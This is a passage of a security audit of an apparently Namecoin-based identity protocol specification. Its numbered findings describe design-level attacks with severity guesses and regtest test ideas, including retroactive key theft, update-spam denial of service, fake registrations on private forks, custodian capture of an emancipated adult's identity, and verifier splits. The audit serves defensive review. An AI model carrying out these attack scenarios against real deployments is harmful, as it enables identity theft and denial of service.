  3. Write `link.release` and `link.notary` set to the attacker's keys. Gatekeepers and origin verifiers pinned to (name, registration) keep trusting, since `custody_broken=false`.

  The legitimate owner has no contest window.
- **Property violated:** "Eternal" historical validity; a safe successor boundary.
- **Why the spec permits it:** Isolation is keyed on sighash flags, not key continuity. The mandated two-transaction emergency design makes a thief's post-rotation back-dated `0x0b` indistinguishable from the owner's.
- **Expected vs required verifier behaviour:** For example, a post-rotation `0x0b` should reach back only to the rotation height unless it is carried in the rotation transaction signed by the old policy; rotation-invariant pins should get a delay. The spec grants full retroactive power.
- **Severity guess:** HIGH impact, low likelihood, so MEDIUM overall (a design weakness).
- **Phase-2 test idea:** Regtest: theft by rotation, then a back-dated `0x0b`. Verify an old eternal credential; then run a Gatekeeper with a `trusted_release_issuers` pin against an attacker release.

### N-09 Tier-2 tail omission: overclaimed completeness, `entries_seen` blind to post-`at_height` updates, and k≥2 reconciliation still open
- **Anchors:**
  - `PROFILE:69`: "(proving zero skipped updates, zero injected cross-registration updates, and zero hidden `0x0b` breaks)".
  - `PROFILE:53`: `entries_seen` counts only updates at or below `at_height`.
  - `PROFILE:70`: no terminal owner or liveness check when `at_height != null`.
  - `PROFILE:102`: reconciliation "compares cumulative `entries_seen` ... adopts the highest-chainwork valid history"; `PROFILE:164`.
  - `SPEC-02:29`; OPEN-QUESTIONS.md `:13` (OQ-002 open/post-1.0, while the profile is `decided`).
- **Attack:**
  - A presenter ends real-chain pages before a post-`at_height` `0x0b`, or before a `link.*` rotation within D of the tip for live queries, and sets `has_more=false` with fresh headers.
  - With k=2 where one source is attacker-controlled or eclipsed, `entries_seen` agrees by definition.
  - A one-block private fork momentarily has more chainwork than the honest tip and wins "highest-chainwork".
- **Property violated:** Revocation and break completeness for SPV consumers.
- **Why the spec permits it:** There is no UTXO commitment, and the mitigation is open-status yet relied on by decided text.
- **Expected vs required verifier behaviour:** The text implies hidden breaks are impossible; in practice they are not detectable.
- **Severity guess:** MEDIUM (an acknowledged class, but the stated mitigation is ineffective as specified).
- **Phase-2 test idea:** Page omitting a post-`at_height` `0x0b`, expecting ADMIT; simulate reconciliation with one honest and one omitting source.

### N-10 Uncapped post-16,384 `0x0b`/custody scans (resource exhaustion), inconsistent with SPEC-04's index-capped `0x10`
- **Anchors:** `SPEC-02:156` ("across ALL confirmed updates (including `updates[16384:]`, NEVER truncating ...)"), `:334`; `PROFILE:71(ii)` (post-`at_height` in-segment `0x0b` frames "remain collected"), `:50` (`limit≤64`, 4 MiB pages); `SPEC-04:258` ("capped at `u_idx < max_name_history_entries`", "post-cap `u_idx >= 16384` `0x10` updates ... forfeit veto").
- **Attack:** The current owner or successor (buyer, cold-key thief, or `either_of_2` co-holder) chains 10^5–10^6 minimum-fee `OP_NAME_UPDATE`s and hides a `0x0b` deep beyond index 16,384. Every historical verification of that registration (eternal items, logs, origins) must scan everything. Tier-2 needs N/64 pages, so honest proofs become unproducible. Meanwhile the origin automaton ignores `0x10` cancels past index 16,384 while honouring `0x0b` there.
- **Property violated:** Bounded verification cost; consistent caps across layers.
- **Why the spec permits it:** Scans are explicitly uncapped, and no page or time budget is defined.
- **Expected vs required verifier behaviour:** A defined DoS bound with a fail-closed or fallback outcome; the spec instead requires unbounded scanning.
- **Severity guess:** MEDIUM.
- **Phase-2 test idea:** Regtest spam of 20k–50k updates with `0x0b` at index 17k: time Tier-1 and Tier-2; test a `0x10` at index 17k during a pending `0x0c`.

### N-11 ChainView ABI holes split verdicts: vacuous `sighash_bytes`, selector malleation, OP_RETURN dedup, unconstrained map keys, adapter expiry fields
- **Anchors:**
  - `conformance/schemas/chainview.schema.json#/$defs/ChainViewPrevInput/properties/sighash_bytes` (`:84`): no `minItems`, and no rule for which witness items count.
  - `#/$defs/ChainViewOpReturn` (`:44`): `vout` optional — vs `SPEC-02:68` and `:270`, which dedup on exact (vout, spk, value).
  - `#/$defs/ChainViewTx/properties/outputs` (`:222`), `#/properties/blocks` (`:325`), `block_times` (`:329`): no `propertyNames`.
  - `#/$defs/ChainViewLineage/properties/expired`, `expires_at_height` (`:162-163`) — vs `SPEC-02:38` (D is owned locally).
  - `SPEC-02:208`: "NEVER scanning an OP_IF branch selector element as a DER signature" is stated only for W.
- **Attack / split:**
  - (a) A transfer with `sighash_bytes:[]` passes `all(b==0x01)` vacuously, so it is authorized with no break.
  - (b) A miner malleates a branch-template owner's selector `01`→`02` or `""`→`00`. The txid is unchanged and MINIMALIF is policy only. Adapters that harvest the last byte of every witness item flip `SIGHASH_ALL`, making frames inert or creating a custody break.
  - (c) The same OP_RETURN appears in `opreturns[]` without `vout` and in `outputs{"0"}`: counted twice gives `CHAIN_FRAME_INVALID`.
  - (d) Output keys `"1"` and `"01"`, or `block_times` key `" 5"` (Python `int` accepts it, Go `Atoi` rejects it).
  - (e) `expired:false` while H ≥ h+D.
- **Property violated:** One deterministic verdict per snapshot.
- **Why the spec permits it:** Loose schema plus unspecified extraction semantics.
- **Expected vs required verifier behaviour:** The schema should require `minItems ≥ 1` and require `vout`, define extraction, and add key patterns. Currently it is implementation-defined.
- **Severity guess:** MEDIUM-LOW. Tier-1 adapters are local, but conformance divergence and miner-driven (b) are real.
- **Phase-2 test idea:** ChainView fixtures (a)–(e) run across runners.

### N-12 A reorg that collapses Witness Profile W causality permanently invalidates batch and child grants (`CHAIN_TX_CONSTRUCTION`, non-retryable)
- **Anchors:** `SPEC-02:206`, `:210-212` (only the presented linkage may sit at `h_A`; every other input must be `< h_A`; T's funding must be `< h_T`; the "SHOULD … `>= 6` blocks deep" note covers funding coins only); `registry/refusal-codes.json` `CHAIN_TX_CONSTRUCTION` (`retryable:false`).
- **Attack:** The issuer confirms `T_1..T_n` at one confirmation, then broadcasts `0x02` anchor A. A miner performs a 2-block reorg and re-mines all `T_i` and A in one block. For every leaf j, the sibling linkage inputs now sit at `h_A`, giving `CHAIN_TX_CONSTRUCTION` for every leaf. The same applies to T plus a young funding coin for a single `0x01`.
- **Property violated:** Validity should be stable under benign or adversarial reordering of already-valid transactions.
- **Why the spec permits it:** Strict same-block causality is enforced, with no depth guidance for T relative to A.
- **Expected vs required verifier behaviour:** Permanent refusal; the issuer must re-issue.
- **Severity guess:** MEDIUM-LOW (griefing).
- **Phase-2 test idea:** Regtest reorg collapse, then verify each leaf.

### N-13 Trust-root override cancellation "via an owner-authored `SIGHASH_ALL` `OP_NAME_UPDATE`" has no defined trigger
- **Anchors:** `SPEC-03:208` ("... OR the name's cold `owner_policy` (via an owner-authored `SIGHASH_ALL` `OP_NAME_UPDATE`) MAY cancel the override").
- **Attack:**
  - (a) A malicious admin starts an override. The owner does a plain renewal intending to cancel. An implementation that expects a marker, frame, value or specific height window does not recognise it, so the attacker's trust root activates at `h_start+1008` (host takeover).
  - (b) Conversely, routine or automatic renewals silently cancel a legitimate break-glass override.

  The spec leaves undefined: which registration counts, whether the window is [`h_start`, `effective_height`) inclusive, whether a transfer or non-ALL update counts, and whether a durable marker is written.
- **Property violated:** Deterministic override and cancel semantics.
- **Why the spec permits it:** It is a one-clause rule with no algorithm.
- **Expected vs required verifier behaviour:** Outcomes diverge between implementations.
- **Severity guess:** MEDIUM-LOW.
- **Phase-2 test idea:** Start an override, then place updates at `h_start`, `h_start+1`, `eff−1`, and `eff` (plain, 0x81, transfer); compare implementations.

### N-14 Tier-2 cannot enforce Namecoin name-DB consensus, and `expected_registration` is optional, allowing fake registrations
- **Anchors:** `PROFILE:66` ("Optional caller `expected_registration`"), `:67` (Page 1 checks only `HASH160(rand||name)`), `:80-81`; `SPEC-02:51` (uniqueness, 12-block maturity, expiry are consensus-only facts); `SPEC-02:29`.
- **Attack:** On a private fork (with N-02 no race is needed), mine a `FIRSTUPDATE` for the live name `id/v`. Its output is either the victim's scriptPubKey (non-self-funded), or the attacker's followed by a `SIGHASH_ALL` transfer to the victim's scriptPubKey. On real Namecoin this is invalid (`tx-firstupdate-existing-name`). With no `expected_registration` and `require_writer=false`, the result is ADMIT "live, owner matches, value {}". This masks the real registration's `custody_broken`, `0x13`, or `link.*` state, or makes the victim appear role-less.
- **Property violated:** Registration uniqueness and identity.
- **Why the spec permits it:** SPV cannot see the name DB, and no MUST requires a registration pin.
- **Expected vs required verifier behaviour:** `expected_registration` should be mandatory, or the result flagged non-authoritative. The spec permits ADMIT.
- **Severity guess:** LOW-MEDIUM.
- **Phase-2 test idea:** Construct the fork page and verify without `expected_registration`.

### N-15 Tier-1/Tier-2 parity gaps on custody segments and the rebind knob
- **Anchors:**
  - `SPEC-02:153`: the break occurs at the hop out of a "prior `unsupported_script`".
  - `SPEC-02:156`: "including a theft transfer into an `unsupported_script`".
  - `PROFILE:68`: the break is defined only for a transfer failing `SIGHASH_ALL`.
  - `PROFILE:71(iv)`: a "SegWit-to-`unsupported_script` ... update" is a break.
  - `PROFILE:71`: `allow_unresolved_voluntary_rebind` exists only in Tier-2 (default undefined; absent from `SPEC-02:271`).
  - Prose `PROFILE:75` ("both with AND without a BIP-141 coinbase witness commitment") vs `schemas/profile-artifact.schema.json#/$defs/LegacyFirstUpdateProof` description ("mined in an all-legacy block without a BIP-141 coinbase witness commitment").
- **Attack:** A SegWit→P2PKH/P2TR `SIGHASH_ALL` transfer at h1, and back to SegWit at h2. On Namecoin, P2TR is anyone-can-spend, so a miner can make the h2 hop. The new owner then emits `0x0b(h_c ∈ [h1,h2))`. Tier-1 puts `h_seg` at h2 (frame inert); Tier-2 puts it at h1 (frame effective, or stops at h1). Separately, Tier-2 callers with `allow_unresolved_voluntary_rebind=true` accept states Tier-1 refuses.
- **Property violated:** The "100% Tier-1/Tier-2 parity" claimed in the text.
- **Why the spec permits it:** Divergent definitions of where the break occurs.
- **Expected vs required verifier behaviour:** Different `h_seg` and frame effect between tiers.
- **Severity guess:** LOW-MEDIUM.
- **Phase-2 test idea:** Dual-tier run on this lineage; legacy `FIRSTUPDATE` in a block that has a witness commitment.

### N-16 The "unconditional pre-`h_seg`" custody rule is not operationalized in the name-history algorithms
- **Anchors:** `SPEC-05:128`, `:170` ("enforced unconditionally ... whenever `log_root_height < h_seg` or a pre-`h_seg` `TrustedEpochAnchor` / `expected_log_id` is supplied"); `SPEC-02:156`; `PROFILE:68-71`. The brief's `ColdNamecoinObserver` "Step 4b" appears nowhere in `spec/`, `profiles/`, `schemas/`, `registry/`, `conformance/schemas/`, `CONFORMANCE.md` or `OPEN-QUESTIONS.md`.
- **Attack:**
  - A caller opts out (`require_custody_chain=false`) with only an `expected_log_id`, whose root height is unknown to the verifier: one implementation enforces, another does not.
  - A thief's log rooted in the very block of the custody break (`log_root_height == h_seg`) is not "pre-`h_seg`", so the opt-out is honoured and the thief's same-block log is admitted.
- **Property violated:** Deterministic custody gating of logs.
- **Why the spec permits it:** "Pre-`h_seg` `expected_log_id`" is undefined, and the operative cold-observer step is not in the normative corpus.
- **Expected vs required verifier behaviour:** Implementations diverge.
- **Severity guess:** LOW-MEDIUM.
- **Phase-2 test idea:** Run `verify_log_checkpoint` with opt-out and only `expected_log_id`, across a break at the same height as `h_cp1`.

### N-17 Benign or wallet-induced events latch `custody_broken` permanently (and P2TR is anyone-can-spend on Namecoin)
- **Anchors:** `SPEC-02:153` (prior `unsupported_script` → `custody_broken=true`), `:156` (monotonic latch), `:127`, `:137` (canonical v0 templates only), `:48` ("Taproot inactive"); `SPEC-03:38` (`destAddress` footgun); `SPEC-05:128` (`require_custody_chain` default true).
- **Attack:** The owner, or an attacker controlling wallet construction, uses unsorted `multi()` P2WSH, P2SH-P2WSH, or a renewal without `destAddress` paid to a legacy or bech32m change address. The next spend is a custody break, so the registration can never again issue default-verifiable credentials, notary acts, releases or logs. A bech32m name output can be swept by any miner.
- **Property violated:** Liveness of honest identities.
- **Why the spec permits it:** Classification is by canonical template only, and the latch is permanent.
- **Expected vs required verifier behaviour:** A warning or recovery path vs a permanent latch.
- **Severity guess:** LOW-MEDIUM.
- **Phase-2 test idea:** Regtest with an unsorted 2-of-3 name followed by renewal; and a P2TR transfer.

### N-18 P2A/TRUC fast revocation assumes nc28 package relay at merge-mining pools
- **Anchors:** `SPEC-02:321-326`; OPEN-QUESTIONS.md `:16` (OQ-006 open); `SPEC-03:59` (disposable seals MUST use P2A).
- **Attack:** An attacker holding a stolen auth or device key benefits while the zero-fee v3 `tx_revoke` parent cannot reach miners: pools running pre-nc28 nodes reject zero-fee parents and have no 1p1c relay. Verifiers whose own mempool lacks the package see the seal as unspent and admit. Revocation stalls indefinitely.
- **Property violated:** Timely revocation.
- **Why the spec permits it:** Production propagation is open, but the revocation format is decided and mandatory.
- **Expected vs required verifier behaviour:** Admission continues.
- **Severity guess:** LOW-MEDIUM.
- **Phase-2 test idea:** Regtest with one legacy-version miner node; measure inclusion and verifier verdicts.

### N-19 Refusal registry marks permanent conditions as retryable
- **Anchors:** `registry/refusal-codes.json:38` (`NAME_HISTORY_UNAVAILABLE` `retryable:true`), `:51` (`ORIGIN_STATUS_INCOMPLETE` `retryable:true`) — vs `SPEC-02:38`, `:334` (>16,384 "permanent") and `:271-272` (`0x13` / `0x15`–`0x1f` forward-only).
- **Attack:** Clients loop retrying a permanently dead identity (retry storm), or treat a permanent poison pill (N-04) as transient and keep stale caches.
- **Property violated:** Registry/prose consistency (`SPEC-00:113`).
- **Why the spec permits it:** One code is overloaded for transient and permanent causes.
- **Expected vs required verifier behaviour:** The registry flags should match the prose.
- **Severity guess:** LOW.
- **Phase-2 test idea:** A >16,384 fixture; check the runner's retryable output.

### N-20 Retarget `epoch_start_time` is ambiguous when the checkpoint or page start sits on a retarget boundary
- **Anchors:** `PROFILE:58` ("holds `nTime(nHeightFirst)` for the next mainnet retarget boundary"; "When a page crosses ... B"), `:101`; `schemas/profile-artifact.schema.json#/$defs/TrustedHeaderCheckpoint`.
- **Attack:** With a checkpoint at `B = k·2016`, it is undefined whether "next" means B or B+2016, and whether `headers[0].height == B` counts as "crossing". Implementations disagree on actual timespan at B+2016. One rejects the honest chain; the other may accept a wrong `nBits` on a private fork.
- **Property violated:** Exact `nc28` retarget parity.
- **Why the spec permits it:** Boundary semantics are unspecified.
- **Expected vs required verifier behaviour:** Divergent accept/reject.
- **Severity guess:** LOW.
- **Phase-2 test idea:** Mainnet headers around 2016-multiples with the checkpoint exactly at B.

### N-21 A same-block custody break (`h_seg == at_height`) is not stopped (strict `>`)
- **Anchors:** `SPEC-02:156` ("stopping strictly once ... `current_h_seg > at_height`"), `PROFILE:71(iv)`; `SPEC-04:258` ("zero `tx_index` dependence").
- **Attack:** A thief times a non-ALL theft into the block containing the victim's legitimate credential or `0x14` anchor. The `at_height` snapshot then includes the break, so `custody_broken=true` and the owner mismatches: legitimate same-block items are refused, and the post-break owner's `0x0b(h_c = h_seg)` reaches them.
- **Property violated:** Intra-block fairness of the custody boundary.
- **Why the spec permits it:** Block-granular, strict comparison.
- **Expected vs required verifier behaviour:** Refusal.
- **Severity guess:** LOW.
- **Phase-2 test idea:** Same-block theft plus anchor on regtest.

### N-22 A mempool-observed owner `link.grant` change writes a permanent `NAME_ROLE_CHANGED` closure even if it never confirms
- **Anchors:** `SPEC-03:44` ("`tip_height + 1` for a mempool update"; durable closure), `SPEC-02:157`; `registry/refusal-codes.json:40` `NAME_ROLE_CHANGED` (`creates_closure:true`).
- **Attack:** With a 1-of-n or `either_of_2` owner policy, any single key holder broadcasts an RBF-able link rotation and then replaces it. Stateful verifiers permanently close every grant with `recent_block < tip+1`; fresh verifiers do not, so verdicts diverge.
- **Property violated:** Stateful and fresh verifiers should agree.
- **Why the spec permits it:** Closure on a mempool observation, with no confirmation requirement.
- **Expected vs required verifier behaviour:** Permanent closure vs open.
- **Severity guess:** LOW.
- **Phase-2 test idea:** Mempool rotation, replace via RBF, compare stateful and fresh runs.

### Defended (no-exploit) observations
- **Re-registration of an expired name to hijack pinned identities:** defeated. `NamePin`, `ActorRegistrationPin` and `TrustedOriginIssuerPin` pin the registration outpoint, and named accounts pin it too (`SPEC-03:135`, `:191`; `SPEC-04:35`; `SPEC-02:28`).
- **NAME_NEW front-running / squatting into owner authority:** the salted 2-step flow plus a 12-block minimum; only a self-funded `FIRSTUPDATE` is owner-authored, and registrar-funded ones are inert (`SPEC-02:51`, `:152`).
- **Expiry off-by-one:** live iff `H < h + D`; renewal at `≤ h + D − 1`; Tier-2 `h_i < h_{i−1} + D`. All match nc28 `isExpired` (`SPEC-02:51`, `PROFILE:69-70`).
- **Skipped middle updates or cross-registration injection:** prevented by the `prev_input`/outpoint spend-chain linkage (`SPEC-02:153`, `PROFILE:69`).
- **Same-height cross-page reordering:** prevented by `last_block_hash` plus a strictly increasing `tx_index` when heights are equal (`PROFILE:68`).
- **Zero-PoW header substitution:** `block_header_hex` must equal `headers[h]` and hash to `block_hash` (`PROFILE:69`).
- **64-byte transaction Merkle forgery, CVE-2012-2459, and depth confusion:** non-64-byte checks, odd-index duplicate guard, and coinbase-pinned `D_tree` (`PROFILE:75-77`, `:116`).
- **Negative or overflowing `nBits` and zero mantissa:** `compact_to_target` matches `SetCompact` and rejects all three (`PROFILE:134-149`).
- **Retarget underflow, timewarp and off-by-one:** signed 64-bit, clamped, `nBlocksBack` as in Namecoin (`B ≥ 18144` ⇔ `H ≥ 20160`), consistent between `:58` and `:101`.
- **Recursive AuxPoW parent, chain-ID reuse, multiple merged-mining headers, slot index:** all checked (`PROFILE:97`, `:120-133`).
- **BIP-141 commitment choice and reserved value:** last matching output; exactly one 32-byte value (`PROFILE:78-79`).
- **Floating unseeded `headers[0]` on mainnet:** a checkpoint is mandatory, and `recent_11_times` length and last-time are bound (`PROFILE:55-56`).
- **Presenter-forged cursor fields (`h_seg`, `custody_broken`, `tip_value_validated`):** the cursor is verifier-carried with equality checks (`PROFILE:67-68`).
- **Witness-stripping a SegWit `FIRSTUPDATE` into a `LegacyFirstUpdateProof`:** refused when the previous output is SegWit, and legacy proofs are always non-authorizing (`PROFILE:75`).
- **P2A, P2TR or bare multisig misparsed as `OP_NAME_NEW` (opcode `0x51`):** the exact grammar plus witness-program exclusion prevent it (`SPEC-02:127`, `:139`).
- **`OP_NAME_*`-prefixed output masquerading as a seal:** stripping is forbidden on non-name seals (`SPEC-02:142`).
- **Non-owner values (non-UTF-8, >520 B, non-JCS) bricking the name:** inert (`SPEC-02:138`, `:154`). The frame-ordering ambiguity is covered in N-07.
- **Post-theft update spam erasing a pre-theft `0x0b`:** scanning continues beyond 16,384 entries, with stop-at-`h_seg` (`SPEC-02:156`). The cost issue is N-10.
- **Retroactive 16,384-entry cliff for historical queries:** the count is restricted to `confirmed_height ≤ at_height` (`SPEC-02:38`; `PROFILE:53`).
- **Branch-selector malleation on W anchors:** `CastToBool` plus exact shape (`SPEC-02:208`). The name-history ABI gap is N-11.
- **Script-policy aliasing** (`either_of_2` with a 2-of-2 `a` vs `arbiter_or_both`; `02X`/`03X` pairs; 1-of-1 object form): rejected (`SPEC-02:81`, `:91`, `:97`).
- **Linkage `seal_vout+1` uint32 wrap:** prevented by `SealVout ≤ 0xFFFFFFFE` (`schemas/common.schema.json#/$defs/SealVout`).
- **SLSC sibling counted as a duplicate SLNK:** explicitly ignored (`SPEC-02:267`). Frame lengths are internally consistent (42/50/74/78/82 B; `SPEC-02:223-249` vs `registry/opreturn-actions.json`).
- **Tip-age unsigned underflow and future-dated headers:** signed arithmetic plus durable `first_sight` (`SPEC-02:64`, `:184`).
- **Observation TOCTOU and lagging reading node:** bracket checked first; `LAG=1`; a single healthy peer can veto but cannot force acceptance (`SPEC-02:63`, `:66-67`, `:182-183`).
- **Unregistered network slugs, or security keyed on `network=="main"`:** fail-closed `CHAIN_MISMATCH`; security gated on `is_regtest` (`SPEC-02:38`).
- **Withholding off-chain `log_seal` break documents:** cold verifiers reconstruct candidate digests from chain data (`SPEC-05:114`).
- **Legacy 42/74 B `0x0c`/`0x13` frames:** rejected (`SPEC-02:241`, `:271`).
- **Multiple name operations in one transaction:** impossible under nc28 consensus (one name input and one name output); the lineage model is per name output.
- **High-S or historical non-`0x01` signatures causing rejection of mined history:** accepted as consensus-valid and classified non-authorizing (`SPEC-02:153`, `:207`; `PROFILE:84`).
- **`0x02` Merkle duplication second-preimage:** odd-node promotion plus leaf/node tags (`SPEC-02:280-288`).

---

## G — Origin & Guardianship State Machine (sub-reviewer G, verbatim)

### G-01 A recovery opened before majority and maturing after it turns the custodians' registration into the "emancipated adult"
- **Anchors:** SPEC-04:193 (State 4 Path 2: "strict post-trigger promotion timing: EITHER `h_rec + delay_blocks >= h_capacity_anchor` (…allowing key recovery to fresh `K2 != K1`…) OR `block_times[h_rec + delay_blocks] >= T`"; `u_self` "MAY occur before `h_promo`"; disjointness "excluding post-trigger `B_rec`"; "a childhood `0x0c` promoted before `T` MUST NEVER auto-emancipate"); SPEC-04:192 (State 3: former guardians lose the `0x10` veto); SPEC-04:195 (rationale: "prevents colluding custodians from faking a self-transfer… to impersonate the newly adult subject"); SPEC-04:207,217,262 (an adult in State 4 MAY cancel later `0x0c`s); SPEC-00:72 (a ward's name is held by a custodian `ScriptPolicy`); SL-ORIG-011/013/014.
- **Attack:** Custodians C hold the ward's name `B_1`. About `D_rec` blocks before `T` they claim key loss (or ask for a custodian change). The court (`disposer+arbiter`, acting honestly) confirms `T_rec` at h=1000, with MTP(1000) < T. Its target `B_c` is a self-funded registration that C created with `link.origin=origin_id` under C's key `K_c1`. Nobody cancels: C has no reason to, and the subject holds no `active_reg`. At `h_promo`=2008, MTP ≥ T (or a `capacity/1` was confirmed at 1500), so Phase 2 promotes `B_c` as a post-trigger Path-2 recovery. C then makes an authorized transfer of `B_c` from `K_c1` to a fresh `K_c2`, followed by a `K_c2` SIGHASH_ALL self-update. That self-update counts as `u_self`, so State 4 starts at `max(h_promo, H_self)` with the effective policy set to C's key. `K_c2` never appeared before the trigger, so the disjointness check passes. State 4 is sticky, and C (now "the adult") can 0x10-cancel any corrective court `0x0c`.
- **Property violated:** State 4 is supposed to require authenticated *subject* keys (SPEC-04:195). The step from ward to autonomous should go to the subject. The court should be able to correct the outcome.
- **Why the spec permits it:** Path 2 constrains only when the recovery *matures*. It does not constrain `h_rec`, the target owner, or `u_self` timing, and it explicitly allows a key other than `capacity/1.subject_new_owner_policy` ("fresh K2 != K1"). The "childhood 0x0c" exclusion covers only promotion *before* T. In State 3 nobody can veto.
- **Expected vs required verifier behaviour:** Expected: a `0x0c` opened before the trigger must not emancipate. At minimum it should be bound to `subject_new_owner_policy` or require `h_rec` after the trigger. As written, the spec requires the verifier to admit State 4 for C. The flip side: if "excluding post-trigger B_rec" is read as excluding only `B_rec`'s post-trigger updates, every legitimate Path-2 recovery whose `B_rec` FIRSTUPDATE predates the trigger overlaps with itself and stays in `GUARDIAN_TRANSFER_PENDING` forever (a brick). Either reading is a problem, and the two readings split verifiers.
- **Severity guess:** BLOCKER. Custodians can permanently capture an adult identity through an honest court action, and the court cannot undo it.
- **Phase-2 test idea:** person origin with `guardian_policy` and `nr.delay=1008`. Bind `B_1` at 100. `B_c` FIRSTUPDATE (self-funded, `link.origin`, `K_c1`) at 900. `T_rec` at 1000 with MTP < T and `block_times[2008]` ≥ T. Transfer `K_c1→K_c2` at 2010, `K_c2` self-update at 2011. Evaluate at 2020 and expect anything except State 4 for `K_c2`. Variants: a `capacity/1` at 1500 naming `K_subj`; and a legitimate `B_rec` with its FIRSTUPDATE before T, checking for a self-overlap brick.

### G-02 Rules applied "before loop scheduling" (overlap, 16-cap, "second T_rec while pending") disagree with the same-height phase order
- **Anchors:** SPEC-04:258 (pre-index: "NEVER … overlapping `0x13` while `pending_reb` is open … skipped prior to automaton loop scheduling"); SPEC-04:241-242 ((i) cap "short-circuited prior to automaton loop scheduling"); SPEC-04:262-264 (Phase 3 cancellations run before Phase 4 new proposals); SPEC-04:256 (`0x10` channel on `b2_reg`); SPEC-04:208(4), 230 (a second `T_rec` while one is pending sets `recovery_burned`); SPEC-04:251 ("agrees 100%").
- **Attack:** *Variant A (any State-4 owner, or a thief with the B_1 key):* `pending_reb_1` (`cand_1`→`b2_reg_1`) is opened at 1000 with D=144. `T_offer_2` on `b2_reg_2` confirms at 1050. Block 1100 carries an owner-authored `0x10(cand_1)` on `b2_reg_1` and `T_rebind(cand_2)` on `B_1`. These touch different names, so there is no mempool name-op conflict and both relay. A phase-order verifier cancels `reb_1` in Phase 3, opens `reb_2` in Phase 4, and promotes `cand_2` at 1244. A pre-scheduling verifier sees `reb_1` still open, treats `cand_2` as "overlapping" and therefore inert, and keeps `B_1`. *Variant B:* `pending_rec_1` is open, and block H carries the owner's `0x10(H_rec1)` plus the court's `T_rec2` spending `(T_rec1, next_vout)`. Phase order gives a valid `pending_rec_2`. A recovery-seal walk that checks the window [h_rec1, h_rec1+D) gives `recovery_burned`, which forbids recovery forever. *Variant C:* the cap counter is computed statically (counting frames) versus dynamically (counting aborts).
- **Property violated:** All verifiers with the same chain view should agree on `(active_id, …, recovery_burned)` (SPEC-04:251), with no split-brain.
- **Why the spec permits it:** The inertness, overlap, cap and burn predicates are declared to apply "prior to automaton loop scheduling", yet they depend on Phase 2/3 outcomes at the same height. No normative point within height H is fixed for evaluating them.
- **Expected vs required verifier behaviour:** Expected: one deterministic outcome, which the phase model implies. The text, however, licenses both outcomes.
- **Severity guess:** HIGH. Two ordinary transactions split the network on which registration is the identity, and variant B can permanently burn recovery at some verifiers.
- **Phase-2 test idea:** Replay the sequence and record `(active_id, active_seq, recovery_burned)` at 1250 under both evaluation points. Also run variant B, with the cancel and `T_rec2` in one block.

### G-03 Former guardianship institutions keep a lifetime kill switch over an emancipated adult
- **Anchors:** SPEC-04:186 ("A verifier evaluating any action for an origin-certified actor walks `origin/1`, `status_seal`, `roster_seal`, `binding_seal`, and active slot seals"); SPEC-04:161 (a spent `roster_seal` with no `roster/1` presented means `ORIGIN_STATUS_INCOMPLETE`); SPEC-04:149 (slots become `closed` only on a `capacity/1` transfer or `end/1`, not on Path-2 emancipation); SPEC-04:128,130 (a missing vacant or spending tx, or more than 256 transitions, means `ORIGIN_STATUS_INCOMPLETE`); SPEC-04:193 ("slots permanently closed", silent on the roster); SPEC-04:61 (minimal backup `{origin/1, active B_k}`); SPEC-06:154 (`ORIGIN_STATUS_INCOMPLETE` is checked for every origin-certified issuer).
- **Attack:** After State 4 is reached (by either path), `disposer+arbiter` co-spend `roster_seal`, either with a well-formed `0x0f` whose `seallink-guardian-roster/1` JSON they never release, or with no `0x0f` at all. Every verifier that follows line 186 then refuses the adult with `ORIGIN_STATUS_INCOMPLETE` permanently. For Path-2 adults, whose slots never become `closed`, the same pair can also push a slot spine past 256 transitions, or anchor a `0x0d` and withhold the `guardian/1` record.
- **Property violated:** One-way autonomy (ward → autonomous); State-4 stickiness; the minimal-backup claim; SL-ORIG-015 ("deadlocked or burned rosters remain recoverable").
- **Why the spec permits it:** No rule exempts emancipated origins from walking the roster and slot spines. The fail-closed rule is unconditional. `roster_seal` cannot be re-keyed off-chain (OPEN-QUESTIONS §4).
- **Expected vs required verifier behaviour:** Expected: the roster and slot spines are ignored once State 4 is reached (or the slots are closed). As written: walk them and fail closed.
- **Severity guess:** HIGH. Two parties with no legitimate power after majority can brick an adult person or agent for life. Neither `0x0c` nor `0x13` can repair an origin-level spine.
- **Phase-2 test idea:** Path-1 emancipation at 5000. At 6000, spend `roster_seal` with `0x0f(X)` and omit `roster_records`. An autonomous grant at 6100 should be admitted; check whether the reference refuses. Repeat for a Path-2 adult with a `0x0d` on a vacant slot.

### G-04 The `0x10` "PROVIDED" clause, read literally, locks adults whose majority date has been disclosed out of their own veto
- **Anchors:** SPEC-04:217 ("PROVIDED the origin was NOT in State 3 … when opened to `T`, `cancel_block_time` … MUST be present and strictly `< T` …; and `h_cancel < h_capacity_anchor` for any confirmed `capacity/1`, UNLESS … `h_emancipated < h_cancel`"); SPEC-04:262 (Phase 3: "an already-emancipated `State 4` origin MAY cancel"); SPEC-04:177,193 (calendar Path 2 needs T to be disclosed; T disclosure is forced after any historical `0x10` during a `pending_rec`); SPEC-04:227 ("not locked out at its own block_height/block_time"); SPEC-04:208 (the automaton is a pure function of chain data).
- **Attack:** Subject S emancipated through calendar Path 2, so T is disclosed in every bundle. Rogue `disposer+arbiter` from `name_recovery` open a `0x0c` to their own registration at 4000. S confirms `0x10(H)` at 4010, when MTP ≥ T. A verifier that applies the conjunctions literally says T is disclosed, so `cancel_block_time` must be < T; it isn't, the cancel is ignored, and the rogue target is promoted at maturity. A verifier following Phase 3 keeps `B_k`. For `capacity/1` adults the result depends on whether the presenter happens to include `opened_majority_unix`.
- **Property violated:** The State-4 adult's veto (SL-ORIG-014); the claim that the automaton depends only on chain data; adult privacy.
- **Why the spec permits it:** The `UNLESS` attaches syntactically only to the `capacity/1` conjunct. The conjunct on T has no State-4 exception, and it contradicts line 262.
- **Expected vs required verifier behaviour:** Expected: `h_emancipated < h_cancel` overrides every lockout conjunct. The text is contradictory.
- **Severity guess:** HIGH. Literal implementations let rogue recovery parties seize the identity, and everyone else splits from them.
- **Phase-2 test idea:** Path-2 emancipation at 3000. Rogue `T_rec` at 4000, adult `0x10` at 4010 with `block_time` ≥ T. Evaluate after maturity. Run the same on a `capacity/1`-emancipated twin with and without `opened_majority_unix` in the bundle.

### G-05 Guardian-slot closures scoped by `observed_height` make a ward contract's historical validity depend on the verifier
